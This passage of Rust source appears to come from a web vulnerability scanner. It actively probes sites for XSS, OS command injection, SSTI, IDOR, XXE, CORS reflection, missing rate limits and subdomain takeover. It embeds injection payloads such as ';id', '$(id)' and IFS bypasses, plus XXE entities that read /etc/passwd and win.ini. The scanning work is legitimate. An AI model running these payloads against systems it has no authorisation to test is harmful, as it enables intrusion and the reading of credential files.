    let response = client.get(url.clone()).send().await.ok()?;
    if !response.status().is_success() {
        return None;
    }

    let bytes = response.bytes().await.ok()?;
    let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_lowercase();
    let sensitive = [
        "/admin", "/backup", "/config", "/private", "/.git", "/db", "/sql",
    ];
    let matched = sensitive.iter().find(|needle| body.contains(*needle))?;

    Some(finding(
        rule,
        &url,
        Some((*matched).to_string()),
        "active probe",
        format!("robots.txt references a potentially sensitive path containing {matched}."),
    ))
}

async fn check_security_txt(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Option<ScanFinding> {
    let url = base_url.join("/.well-known/security.txt").ok()?;
    let response = client.get(url.clone()).send().await.ok()?;
    if response.status().is_success() {
        let bytes = response.bytes().await.ok()?;
        let body =
            String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_lowercase();
        if body.contains("contact:") {
            return None;
        }
    }

    Some(finding(
        rule,
        &url,
        Some("/.well-known/security.txt".to_string()),
        "active probe",
        "No valid security.txt contact metadata was detected.".to_string(),
    ))
}

async fn check_http_methods(client: &Client, base_url: &Url, rule: &Rule) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    if let Ok(response) = client
        .request(
            Method::from_bytes(b"TRACE").expect("TRACE is a valid method"),
            base_url.clone(),
        )
        .send()
        .await
    {
        if response.status().as_u16() == 200 {
            findings.push(finding(
                rule,
                base_url,
                Some("TRACE".to_string()),
                "active probe",
                format!("TRACE {base_url} returned HTTP 200 — enables Cross-Site Tracing (XST)."),
            ));
        }
    }

    if let Ok(response) = client
        .request(Method::OPTIONS, base_url.clone())
        .send()
        .await
    {
        if let Some(allow) = header_value(response.headers(), "allow") {
            let upper = allow.to_uppercase();
            let dangerous: Vec<&str> = ["PUT", "DELETE", "CONNECT"]
                .iter()
                .copied()
                .filter(|m| upper.contains(m))
                .collect();
            if !dangerous.is_empty() {
                findings.push(finding(
                    rule,
                    base_url,
                    Some("Allow".to_string()),
                    "active probe",
                    format!(
                        "OPTIONS returned Allow: {allow} — dangerous methods present: {}.",
                        dangerous.join(", ")
                    ),
                ));
            }
        }
    }

    findings
}

async fn check_cors_reflect(client: &Client, base_url: &Url, rule: &Rule) -> Option<ScanFinding> {
    let probe_origin = "https://evil.rulescan-probe.invalid";
    let response = client
        .get(base_url.clone())
        .header("Origin", probe_origin)
        .send()
        .await
        .ok()?;

    let acao = header_value(response.headers(), "access-control-allow-origin")?;
    if !acao.trim().eq_ignore_ascii_case(probe_origin) {
        return None;
    }

    let with_creds = header_value(response.headers(), "access-control-allow-credentials")
        .map(|v| v.trim().eq_ignore_ascii_case("true"))
        .unwrap_or(false);

    Some(finding(
        rule,
        base_url,
        None,
        "active probe",
        format!(
            "Probe origin ({probe_origin}) reflected in ACAO: {acao}{}.",
            if with_creds {
                " with ACAC: true — credential leakage risk"
            } else {
                ""
            }
        ),
    ))
}

// ── Reflected XSS probe ──────────────────────────────────────────────────────

fn build_probe_url(
    base: &Url,
    orig_pairs: &[(String, String)],
    probe_key: &str,
    probe_val: &str,
) -> Url {
    let mut url = base.clone();
    {
        let mut qp = url.query_pairs_mut();
        qp.clear();
        if orig_pairs.is_empty() {
            qp.append_pair(probe_key, probe_val);
        } else {
            for (k, v) in orig_pairs {
                qp.append_pair(k, if k == probe_key { probe_val } else { v });
            }
        }
    }
    url
}

async fn check_reflected_xss(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();
    let nonce = "xss7rs"; // short, unique, unlikely to appear naturally

    // Build test cases: (page_url, orig_pairs, param_to_probe)
    // Crawled URLs with real query params first, then generic params on base URL
    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();

    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }

    // Fallback: inject into common param names on the base URL
    for param in &[
        "q",
        "search",
        "query",
        "s",
        "id",
        "name",
        "input",
        "text",
        "msg",
        "message",
        "keyword",
        "term",
        "value",
        "comment",
        "p",
        "title",
        "body",
        "content",
        "description",
        "note",
        "error",
        "redirect",
        "return",
        "next",
        "url",
        "page",
        "ref",
        "from",
        "to",
        "tag",
        "lang",
        "locale",
        "filter",
        "sort",
        "type",
    ] {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }

    'outer: for (url, orig_pairs, probe_key) in &cases {
        // ── Step 1: confirm reflection with a safe nonce ──────────────────
        let nonce_val = format!("{nonce}{probe_key}");
        let nonce_url = build_probe_url(url, orig_pairs, probe_key, &nonce_val);

        let Ok(r1) = client.get(nonce_url).send().await else {
            continue;
        };
        let ct = r1
            .headers()
            .get("content-type")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_lowercase();
        let Ok(b1) = r1.bytes().await else { continue };
        let body1 = String::from_utf8_lossy(&b1[..b1.len().min(max_body_bytes)]);

        // Only HTML responses can have XSS
        let body1_lower = body1.to_lowercase();
        let is_html = ct.contains("text/html")
            || (ct.is_empty()
                && (body1_lower.contains("<html") || body1_lower.contains("<!doctype")));
        if !is_html || !body1.contains(nonce_val.as_str()) {
            continue;
        }

        // ── Step 2: probe with dangerous chars, check if unescaped ───────
        let xss_val = format!("{nonce}<\"'>");
        let xss_url = build_probe_url(url, orig_pairs, probe_key, &xss_val);

        let Ok(r2) = client.get(xss_url).send().await else {
            continue;
        };
        let Ok(b2) = r2.bytes().await else { continue };
        let body2 = String::from_utf8_lossy(&b2[..b2.len().min(max_body_bytes)]);

        // Unescaped '<' means HTML injection → XSS
        let raw_lt = format!("{nonce}<");
        let safe_lt = format!("{nonce}&lt;");
        if body2.contains(raw_lt.as_str()) && !body2.contains(safe_lt.as_str()) {
            let idx = body2.find(raw_lt.as_str()).unwrap_or(0);
            let start = idx.saturating_sub(60);
            let end = (idx + 100).min(body2.len());
            findings.push(finding(
                rule, url, Some(probe_key.clone()), "active probe",
                format!(
                    "Parameter '{probe_key}' reflects unescaped '<' in HTML — XSS injection likely: ...{}...",
                    sample(&body2[start..end], 200)
                ),
            ));
            break 'outer;
        }

        // Unescaped '"' in an attribute context → attribute injection / XSS
        let raw_dq = format!("{nonce}\"");
        if body2.contains(raw_dq.as_str()) {
            let idx = body2.find(raw_dq.as_str()).unwrap_or(0);
            let start = idx.saturating_sub(60);
            let end = (idx + 100).min(body2.len());
            findings.push(finding(
                rule, url, Some(probe_key.clone()), "active probe",
                format!(
                    "Parameter '{probe_key}' reflects unescaped '\"' in attribute context — XSS possible: ...{}...",
                    sample(&body2[start..end], 200)
                ),
            ));
            break 'outer;
        }

        // ── Step 3: JS context check — nonce in <script> block without escaping ──
        // Inject a JS-breaking payload and check if it appears inside script tags
        let js_val = format!("{nonce}'-alert(1)-'");
        let js_url = build_probe_url(url, orig_pairs, probe_key, &js_val);
        let Ok(r3) = client.get(js_url).send().await else {
            continue;
        };
        let Ok(b3) = r3.bytes().await else { continue };
        let body3 = String::from_utf8_lossy(&b3[..b3.len().min(max_body_bytes)]);

        // Check if our marker appears inside a <script> block
        if let Some(script_start) = body3.to_lowercase().find("<script") {
            let script_area = &body3[script_start..];
            if script_area.contains(nonce)
                && !script_area.contains(&format!("{nonce}\\x27"))
                && !script_area.contains(&format!("{nonce}\\'"))
            {
                let idx = script_area.find(nonce).unwrap_or(0) + script_start;
                let start = idx.saturating_sub(40);
                let end = (idx + 120).min(body3.len());
                findings.push(finding(
                    rule, url, Some(probe_key.clone()), "active probe",
                    format!(
                        "Parameter '{probe_key}' reflects unescaped value inside <script> block — JS injection / XSS: ...{}...",
                        sample(&body3[start..end], 200)
                    ),
                ));
                break 'outer;
            }
        }
    }

    findings
}

// ── Rate limiting probe ───────────────────────────────────────────────────────

async fn check_rate_limiting(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let auth_path_keywords = [
        "login", "signin", "auth", "register", "signup", "password", "session", "token", "otp",
        "verify",
    ];
    let probe_paths = [
        "/login",
        "/signin",
        "/auth/login",
        "/api/auth",
        "/api/login",
        "/register",
        "/signup",
        "/api/register",
        "/api/v1/auth",
        "/api/v1/login",
        "/api/v2/login",
        "/forgot-password",
        "/api/password/reset",
        "/api/token",
        "/user/login",
    ];

    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for path in &probe_paths {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }
    for url in crawled_urls {
        let path = url.path().to_lowercase();
        if auth_path_keywords.iter().any(|kw| path.contains(kw)) && seen.insert(url.to_string()) {
            targets.push(url.clone());
        }
    }

    'targets: for target in &targets {
        // Quick existence check — skip 404
        let Ok(init) = client.get(target.clone()).send().await else {
            continue;
        };
        if init.status().as_u16() == 404 {
            continue;
        }

        const REQUEST_COUNT: u32 = 12;
        let mut throttled = false;

        for i in 0..REQUEST_COUNT {
            let Ok(resp) = client
                .post(target.clone())
                .header("Content-Type", "application/x-www-form-urlencoded")
                .body(format!(
                    "username=probe_{i}@rulescan.test&password=wrongpass{i}"
                ))
                .send()
                .await
            else {
                break;
            };
            let status = resp.status().as_u16();
            let has_rl = resp.headers().contains_key("retry-after")
                || resp.headers().contains_key("x-ratelimit-remaining")
                || resp.headers().contains_key("x-rate-limit-remaining")
                || resp.headers().contains_key("ratelimit-remaining");

            if status == 429 || has_rl {
                throttled = true;
                break;
            }
        }

        if !throttled {
            findings.push(finding(
                rule,
                target,
                None,
                "active probe",
                format!(
                    "No rate limiting after {REQUEST_COUNT} rapid POST requests — \
brute-force attacks on this endpoint may be feasible"
                ),
            ));
            break 'targets;
        }
    }

    findings
}

// ── OS Command injection probe ────────────────────────────────────────────────

async fn check_cmd_injection(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Echo marker: unique string only present if command executes
    let marker = "rs7ci9x";
    let echo_payloads: &[(&str, &str)] = &[
        // ── Unix shell metacharacters ─────────────────────────────────────────
        (&format!(";echo {marker}"), "semicolon"),
        (&format!("|echo {marker}"), "pipe"),
        (&format!("||echo {marker}"), "or"),
        (&format!("&&echo {marker}"), "and"),
        (&format!("`echo {marker}`"), "backtick"),
        (&format!("$(echo {marker})"), "subshell"),
        (&format!("& echo {marker} &"), "bg-fork"),
        (&format!("%0aecho%20{marker}"), "newline-encoded"),
        (&format!("%0d%0aecho%20{marker}"), "crlf-encoded"),
        (&format!("';echo {marker};'"), "single-quote-break"),
        (&format!("\";echo {marker};\""), "double-quote-break"),
        // ── Windows cmd.exe ───────────────────────────────────────────────────
        (&format!("& echo {marker}"), "win-amp"),
        (&format!("|echo {marker}"), "win-pipe"),
        (&format!("&& echo {marker}"), "win-and"),
        (&format!("\r\necho {marker}"), "win-crlf"),
        // ── IFS / whitespace bypasses ──────────────────────────────────────
        (&format!(";${{IFS}}echo${{IFS}}{marker}"), "ifs-bypass"),
        (
            &format!(";{marker}=${{IFS}};echo${{IFS}}rs7ci9x"),
            "ifs-var",
        ),
    ];
    // id-output: check for `id` command output patterns
    let id_payloads: &[(&str, &str)] = &[
        (";id", "semicolon"),
        ("|id", "pipe"),
        ("&&id", "and"),
        ("||id", "or"),
        ("$(id)", "subshell"),
        ("`id`", "backtick"),
        (";whoami", "whoami-unix"),
        ("& whoami", "whoami-win"),
        ("%0aid", "newline-id"),
    ];
    let id_sigs: &[&str] = &[
        "uid=0(",  // root
        "uid=33(", // www-data (debian)
        "uid=48(", // apache (rhel)
        "uid=65534(",
        "uid=99(", // nobody variants
        "uid=1000(",
        "uid=1001(",
        "uid=1002(", // first regular users
        "gid=",
        "www-data",
        "nobody",
        "root",
        // Windows whoami output
        "nt authority\\system",
        "nt authority\\network service",
        "iis apppool\\",
    ];

    let cmd_param_names = [
        "cmd", "exec", "command", "ping", "host", "ip", "domain", "filename", "file", "path",
        "dir", "query", "q", "search", "input", "data", "name", "url", "addr",
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            if cmd_param_names.iter().any(|p| k.to_lowercase().contains(p)) {
                cases.push((url.clone(), pairs.clone(), k.clone()));
            }
        }
    }
    for param in &cmd_param_names {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }

    'outer: for (url, orig_pairs, probe_key) in &cases {
        // Baseline must NOT already contain our markers before injection
        let Ok(bl) = client.get(url.clone()).send().await else {
            continue;
        };
        let Ok(bl_bytes) = bl.bytes().await else {
            continue;
        };
        let baseline =
            String::from_utf8_lossy(&bl_bytes[..bl_bytes.len().min(max_body_bytes)]).to_lowercase();
        if baseline.contains(marker) || id_sigs.iter().any(|s| baseline.contains(s)) {
            continue;
        }

        // Echo marker probes
        for (payload, _kind) in echo_payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            if body.contains(marker) {
                let idx = body.find(marker).unwrap_or(0);
                let start = idx.saturating_sub(30);
                let end = (idx + 60).min(body.len());
                findings.push(finding(
                    rule, &probe_url, Some(probe_key.clone()), "active probe",
                    format!("OS command injection: payload '{payload}' → echo marker appeared in response: ...{}...", sample(&body[start..end], 160)),
                ));
                break 'outer;
            }
        }

        // id / whoami output probes
        for (payload, _kind) in id_payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body =
                String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_lowercase();
            for sig in id_sigs {
                if body.contains(sig) {
                    let idx = body.find(sig).unwrap_or(0);
                    let start = idx.saturating_sub(20);
                    let end = (idx + 80).min(body.len());
                    findings.push(finding(
                        rule, &probe_url, Some(probe_key.clone()), "active probe",
                        format!("OS command injection: id/whoami signature '{sig}' found with '{payload}': ...{}...", sample(&body[start..end], 160)),
                    ));
                    break 'outer;
                }
            }
        }
    }

    findings
}

// ── SSTI probe ────────────────────────────────────────────────────────────────

async fn check_ssti(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // 7777*7777 = 60485929 — very unlikely to appear naturally
    let probe_result = "60485929";
    let payloads: &[&str] = &[
        "{{7777*7777}}",    // Jinja2, Twig, Nunjucks, Pebble
        "${7777*7777}",     // Freemarker, Spring EL, Groovy
        "#{7777*7777}",     // Ruby ERB
        "*{7777*7777}",     // Thymeleaf (selection variable)
        "@(7777*7777)",     // Razor (ASP.NET)
        "<%= 7777*7777 %>", // ERB, EJS
        "${{7777*7777}}",   // Jinja2 alternative
        "{{7777*'7777'}}",  // Twig string arithmetic
    ];

    let mut cases: Vec<(Url, Vec<(String, String)>, String)> = Vec::new();
    for url in crawled_urls {
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();
        for (k, _) in &pairs {
            cases.push((url.clone(), pairs.clone(), k.clone()));
        }
    }
    for param in &[
        "q", "search", "template", "name", "msg", "input", "text", "content", "page", "query",
        "lang",
    ] {
        cases.push((base_url.clone(), vec![], (*param).to_string()));
    }

    'outer: for (url, orig_pairs, probe_key) in &cases {
        // Baseline must not already contain the result
        let Ok(bl) = client.get(url.clone()).send().await else {
            continue;
        };
        let Ok(bl_bytes) = bl.bytes().await else {
            continue;
        };
        let baseline = String::from_utf8_lossy(&bl_bytes[..bl_bytes.len().min(max_body_bytes)]);
        if baseline.contains(probe_result) {
            continue;
        }

        for payload in payloads {
            let probe_url = build_probe_url(url, orig_pairs, probe_key, payload);
            let Ok(resp) = client.get(probe_url.clone()).send().await else {
                continue;
            };
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);
            if body.contains(probe_result) {
                let idx = body.find(probe_result).unwrap_or(0);
                let start = idx.saturating_sub(50);
                let end = (idx + 70).min(body.len());
                findings.push(finding(
                    rule,
                    &probe_url,
                    Some(probe_key.clone()),
                    "active probe",
                    format!(
                        "SSTI: payload '{payload}' evaluated to {probe_result} — \
server-side template injection confirmed: ...{}...",
                        sample(&body[start..end], 180)
                    ),
                ));
                break 'outer;
            }
        }
    }

    findings
}

// ── Stored XSS probe ─────────────────────────────────────────────────────────

async fn check_stored_xss(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let nonce = "sxss7rs";
    let xss_val = format!("{nonce}<script>1</script>");

    // Common field names to inject into
    let fields = [
        "comment",
        "content",
        "text",
        "message",
        "body",
        "review",
        "feedback",
        "note",
        "title",
        "description",
        "name",
        "subject",
        "post",
        "reply",
        "data",
    ];

    // Build submission targets: discovered form actions + known paths
    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for url in form_actions {
        if seen.insert(url.to_string()) {
            targets.push(url.clone());
        }
    }
    for path in &[
        "/api/comments",
        "/api/messages",
        "/api/feedback",
        "/api/reviews",
        "/api/posts",
        "/comment",
        "/submit",
        "/api/submit",
        "/contact",
        "/api/note",
        "/api/reply",
        "/guest-book",
        "/api/guest",
    ] {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }

    // Pages to re-check after submission (where stored content might surface)
    let check_pages: Vec<Url> = std::iter::once(base_url.clone())
        .chain(crawled_urls.iter().take(8).cloned())
        .collect();

    'targets: for target in &targets {
        for field in &fields {
            // Submit the XSS payload
            let form_data = vec![(*field, xss_val.as_str())];
            let Ok(resp) = client.post(target.clone()).form(&form_data).send().await else {
                continue;
            };

            // Check POST response itself + redirect destination
            let final_url = resp.url().clone();
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let post_body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]);

            let raw_lt = format!("{nonce}<");
            let safe_lt = format!("{nonce}&lt;");

            if post_body.contains(raw_lt.as_str()) && !post_body.contains(safe_lt.as_str()) {
                findings.push(finding(
                    rule,
                    target,
                    Some(format!("field={field}")),
                    "active probe",
                    format!(
                        "Stored XSS: payload via '{field}' reflected unescaped in POST response"
                    ),
                ));
                break 'targets;
            }

            // If redirect happened, check the redirect destination
            if final_url != *target {
                let Ok(rr) = client.get(final_url.clone()).send().await else {
                    continue;
                };
                let Ok(rb) = rr.bytes().await else { continue };
                let redirect_body = String::from_utf8_lossy(&rb[..rb.len().min(max_body_bytes)]);
                if redirect_body.contains(raw_lt.as_str())
                    && !redirect_body.contains(safe_lt.as_str())
                {
                    findings.push(finding(
                        rule, &final_url, Some(format!("field={field} submitted to {target}")), "active probe",
                        format!("Stored XSS: payload via '{field}' appeared unescaped on redirect destination"),
                    ));
                    break 'targets;
                }
            }

            // Check known display pages for the stored payload
            for page_url in &check_pages {
                let Ok(pr) = client.get(page_url.clone()).send().await else {
                    continue;
                };
                let Ok(pb) = pr.bytes().await else { continue };
                let page_body = String::from_utf8_lossy(&pb[..pb.len().min(max_body_bytes)]);
                if page_body.contains(raw_lt.as_str()) && !page_body.contains(safe_lt.as_str()) {
                    findings.push(finding(
                        rule,
                        page_url,
                        Some(format!("field={field} submitted to {target}")),
                        "active probe",
                        format!(
                            "Stored XSS: payload via '{field}' appeared unescaped on {page_url}"
                        ),
                    ));
                    break 'targets;
                }
            }

            break; // only try first successful field name per endpoint
        }
    }

    findings
}

// ── Subdomain takeover (passive) ──────────────────────────────────────────────

fn check_subdomain_takeover_passive(
    page: &PageSnapshot,
    rule: &Rule,
    findings: &mut Vec<ScanFinding>,
) {
    let body_lower = page.body.to_lowercase();

    let sigs: &[(&str, &str)] = &[
        (
            "there isn't a github pages site here",
            "GitHub Pages — unclaimed repository",
        ),
        ("no such app", "Heroku — unclaimed app"),
        ("no such app.", "Heroku — unclaimed app"),
        ("nosuchbucket", "AWS S3 — unclaimed bucket"),
        (
            "the specified bucket does not exist",
            "AWS S3 — unclaimed bucket",
        ),
        (
            "repository not found",
            "Bitbucket Pages — unclaimed repository",
        ),
        ("not found - request id:", "Netlify — unclaimed site"),
        (
            "fastly error: unknown domain",
            "Fastly — unclaimed CDN origin",
        ),
        (
            "sorry, this shop is currently unavailable",
            "Shopify — unclaimed store",
        ),
        (
            "this uservoice subdomain is currently available",
            "UserVoice — unclaimed instance",
        ),
        (
            "this domain is not configured",
            "Zendesk — unclaimed help center",
        ),
        ("help center closed", "Zendesk — help center closed"),
        ("project not found", "Surge.sh — unclaimed project"),
        (
            "page not found - squarespace",
            "Squarespace — unclaimed site",
        ),
        (
            "404 web site not found",
            "Azure App Service — unclaimed site",
        ),
        (
            "web app you have attempted to reach is not available",
            "Azure — unclaimed web app",
        ),
        (
            "the request could not be satisfied",
            "AWS CloudFront — origin misconfigured",
        ),
        ("doesn't exist", "Ghost — unclaimed blog"),
        ("unrecognized domain", "Unbounce — unclaimed page"),
    ];

    for (sig, service) in sigs {
        if body_lower.contains(sig) {
            findings.push(finding(
                rule,
                &page.url,
                Some(service.to_string()),
                "passive",
                format!(
                    "Subdomain takeover possible: {service}. \
Page contains '{}' — this domain may be claimable on the hosting provider.",
                    sig
                ),
            ));
            return; // one finding per page
        }
    }
}

// ── IDOR probe ───────────────────────────────────────────────────────────────

async fn check_idor(
    client: &Client,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Param names that are likely to be object identifiers
    let id_params = [
        "id",
        "user_id",
        "account_id",
        "customer_id",
        "order_id",
        "product_id",
        "item_id",
        "post_id",
        "doc_id",
        "record_id",
        "uid",
        "pid",
        "oid",
        "aid",
        "userid",
        "fileid",
        "message_id",
    ];

    // Cap total probes to avoid scan bloat
    let mut probes_done = 0usize;
    const MAX_PROBES: usize = 30;

    'urls: for url in crawled_urls {
        if probes_done >= MAX_PROBES {
            break;
        }

        // ── Path-segment IDOR (/users/123, /orders/456/items) ─────────────
        let path = url.path().to_string();
        let segs: Vec<&str> = path.split('/').filter(|s| !s.is_empty()).collect();

        'segs: for (seg_idx, seg) in segs.iter().enumerate() {
            let Ok(orig_id) = seg.parse::<u64>() else {
                continue;
            };
            // Skip 0 and suspiciously large numbers (timestamps / hashes in decimal)
            if orig_id == 0 || orig_id > 10_000_000 {
                continue;
            }

            // Fetch original response first
            let Ok(orig_resp) = client.get(url.clone()).send().await else {
                continue;
            };
            if orig_resp.status().as_u16() != 200 {
                break 'segs; // if original is not 200, skip this URL
            }
            let Ok(orig_bytes) = orig_resp.bytes().await else {
                continue;
            };
            let orig_body =
                String::from_utf8_lossy(&orig_bytes[..orig_bytes.len().min(max_body_bytes)])
                    .to_string();
            if orig_body.len() < 100 {
                break 'segs; // too small to be meaningful data
            }

            for candidate_id in [orig_id + 1, orig_id.saturating_sub(1)] {
                if candidate_id == 0 || probes_done >= MAX_PROBES {
                    continue;
                }
                probes_done += 1;

                let new_path = segs
                    .iter()
                    .enumerate()
                    .map(|(i, s)| {
                        if i == seg_idx {
                            candidate_id.to_string()
                        } else {
                            (*s).to_string()
                        }
                    })
                    .collect::<Vec<_>>()
                    .join("/");
                let mut probe_url = url.clone();
                probe_url.set_path(&format!("/{new_path}"));

                let Ok(resp) = client.get(probe_url.clone()).send().await else {
                    continue;
                };
                if resp.status().as_u16() != 200 {
                    continue; // 403/404 = access control working
                }
                let Ok(bytes) = resp.bytes().await else {
                    continue;
                };
                let probe_body =
                    String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();

                if body_differs_meaningfully(&orig_body, &probe_body) {
                    findings.push(finding(
                        rule,
                        &probe_url,
                        Some(format!("path ID {orig_id} → {candidate_id}")),
                        "active probe",
                        format!(
                            "IDOR: /{} returned 200 with distinct content (orig {}B, probe {}B) — \
different object may be accessible without authorization",
                            new_path,
                            orig_body.len(),
                            probe_body.len()
                        ),
                    ));
                    break 'urls;
                }
            }

            break 'segs; // test only the first numeric segment per URL
        }

        if probes_done >= MAX_PROBES || !findings.is_empty() {
            break;
        }

        // ── Query-param IDOR (?id=123, ?order_id=456) ─────────────────────
        let pairs: Vec<(String, String)> = url
            .query_pairs()
            .map(|(k, v)| (k.into_owned(), v.into_owned()))
            .collect();

        'params: for (key, val) in &pairs {
            let k_lower = key.to_lowercase();
            if !id_params
                .iter()
                .any(|p| k_lower == *p || k_lower.ends_with(&format!("_{p}")))
            {
                continue;
            }
            let Ok(orig_id) = val.parse::<u64>() else {
                continue;
            };
            if orig_id == 0 || orig_id > 10_000_000 {
                continue;
            }

            let Ok(orig_resp) = client.get(url.clone()).send().await else {
                continue;
            };
            if orig_resp.status().as_u16() != 200 {
                break 'params;
            }
            let Ok(orig_bytes) = orig_resp.bytes().await else {
                continue;
            };
            let orig_body =
                String::from_utf8_lossy(&orig_bytes[..orig_bytes.len().min(max_body_bytes)])
                    .to_string();
            if orig_body.len() < 100 {
                break 'params;
            }

            for candidate_id in [orig_id + 1, orig_id.saturating_sub(1)] {
                if candidate_id == 0 || probes_done >= MAX_PROBES {
                    continue;
                }
                probes_done += 1;

                let candidate_str = candidate_id.to_string();
                let probe_url = build_probe_url(url, &pairs, key, &candidate_str);

                let Ok(resp) = client.get(probe_url.clone()).send().await else {
                    continue;
                };
                if resp.status().as_u16() != 200 {
                    continue;
                }
                let Ok(bytes) = resp.bytes().await else {
                    continue;
                };
                let probe_body =
                    String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();

                if body_differs_meaningfully(&orig_body, &probe_body) {
                    findings.push(finding(
                        rule,
                        &probe_url,
                        Some(format!("{key}={val} → {key}={candidate_id}")),
                        "active probe",
                        format!(
                            "IDOR: {key}={candidate_id} returned 200 with distinct content \
(orig {}B, probe {}B) — different object accessible without authorization",
                            orig_body.len(),
                            probe_body.len()
                        ),
                    ));
                    break 'urls;
                }
            }

            break 'params; // test only first matching param per URL
        }
    }

    findings
}

/// Returns true when two response bodies look like genuinely different resources
/// (not the same error/fallback page with trivially different content).
fn body_differs_meaningfully(a: &str, b: &str) -> bool {
    if a == b || b.len() < 100 {
        return false;
    }
    let la = a.len();
    let lb = b.len();
    let larger = la.max(lb);
    let diff = la.abs_diff(lb);
    // Substantial size difference (>8%) OR same size but different first 512 chars
    if diff * 100 / larger > 8 {
        return true;
    }
    // Same-size responses: compare first 512 chars to catch JSON with different field values
    let snippet_a = &a[..a.len().min(512)];
    let snippet_b = &b[..b.len().min(512)];
    snippet_a != snippet_b
}

// ── XXE probe ────────────────────────────────────────────────────────────────

async fn check_xxe(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    // Generic XXE payloads — Unix, Windows, SOAP-wrapped
    let unix_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]><r>&f;</r>";
    let win_payload   = "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///c:/windows/win.ini\">]><r>&f;</r>";
    let soap_payload =
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY f SYSTEM \"file:///etc/passwd\">]>\
<soapenv:Envelope xmlns:soapenv=\"http://schemas.xmlsoap.org/soap/envelope/\">\
<soapenv:Body><r>&f;</r></soapenv:Body></soapenv:Envelope>";

    let unix_sigs: &[&str] = &[
        "root:x:0:0:",
        "/bin/bash",
        "/bin/sh",
        "nobody:x:",
        "daemon:x:",
    ];
    let win_sigs: &[&str] = &["[fonts]", "[extensions]", "for 16-bit app support"];
    // Error signatures that prove the parser IS processing external entities (blind XXE signal)
    let dtd_error_sigs: &[&str] = &[
        "external entity",
        "dtd not allowed",
        "DOCTYPE is disallowed",
        "access to external",
        "external subset",
        "entity was declared",
        "xerces",
        "xml parse error",
        "xmlexception",
    ];

    // Known XML/SOAP/REST endpoint paths
    let xml_paths = [
        "/api",
        "/api/v1",
        "/api/v2",
        "/api/v3",
        "/soap",
        "/ws",
        "/wsdl",
        "/service",
        "/services",
        "/xml",
        "/rpc",
        "/data",
        "/upload",
        "/import",
        "/parse",
        "/convert",
        "/process",
    ];

    // Build target list: known paths + crawled URLs that look like API endpoints
    let mut seen = HashSet::new();
    let mut targets: Vec<Url> = Vec::new();

    for path in &xml_paths {
        if let Ok(url) = base_url.join(path) {
            if seen.insert(url.to_string()) {
                targets.push(url);
            }
        }
    }

    for url in crawled_urls {
        let path = url.path().to_lowercase();
        if (path.contains("/api")
            || path.contains("/soap")
            || path.contains("/ws/")
            || path.contains("/rpc")
            || path.contains("/xml")
            || path.contains("/rest")
            || path.contains("/service"))
            && seen.insert(url.to_string())
        {
            targets.push(url.clone());
        }
    }

    // (payload_body, content_type)
    let probes: &[(&str, &str)] = &[
        (unix_payload, "application/xml"),
        (unix_payload, "text/xml"),
        (win_payload, "application/xml"),
